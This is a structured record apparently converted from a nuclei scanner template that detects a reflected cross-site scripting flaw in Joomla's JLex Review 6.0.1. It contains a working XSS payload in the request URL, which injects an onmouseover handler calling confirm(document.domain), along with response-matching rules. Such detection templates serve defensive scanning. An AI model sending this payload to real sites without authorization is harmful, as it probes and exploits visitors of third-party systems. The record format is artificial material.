# Slot: affc9a2d08a99bb2
## Domain
security/nuclei/medium

## Invariant
Joomla JLex Review 6.0.1 - Cross-Site Scripting

## Context
tags: joomla, xss, vuln
cwe: 
provenance: nuclei-templates/http/vulnerabilities/other/joomla-jlex-review-xss.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/?review_id=1&itwed%22onmouseover=%22confirm(document.domain)%22style=%22position:absolute%3bwidth:100%25%3bheight:100%25%3btop:0%3bleft:0%3b%22b7yzn=1']

## Gate
- word part=body values=['<a href="/?itwed"onmouseover="confirm(document.domain)"style=', 'jlex-review'] cond=and
- status part=body values=[200] cond=or

## Embedding
4fAI+xsE8gLy/gMTBhgK8/MO+gAREA3p6wgD9PnJAez//AEK+/kOCxECAwHz6/4CAQ8X8wT8FPkZEfwK+hXHJAYO8vHu+/79/yANFgTr+gPv9vvw/gwBHxgV/PQp/OfzBvvye/MTBvoP9/3bDP8M+Qrk/OcM/RP8Bf8PBBMQARDyDfcHDfzsEPAAGPn+8fv4+gn3DvgA/Rzv/O8I/vn//wHtADsN2PkQ/Pf1EPPn6v0OFxcLDffsLvgE9fH/COzt/AQUEfT7BeAzHAAC8PgP+A0D4gYM+tkJ+R4bFfEH5oH0/gn1+A3q/RkYEevZ+AEC7vAH8+b78gsHNBYK8AsJBeEKBf8SCAkI/QLe//P58Rr//QP1FA3/+P75BRgK+PUJ8AcEF/P1JQX6DBDt6fURAQcK+vYQ6fwX9Pf26/QK96D0DBPp9xbh9hsLDPkBCAwSBwUB8Ao9F/D/9fwD/fQJDw8J+QD6Cv/4EOz3/eoMCw3yCBD0AwsFA+n58QT3Dwbp

## Metadata
- source: marked
- severity: medium
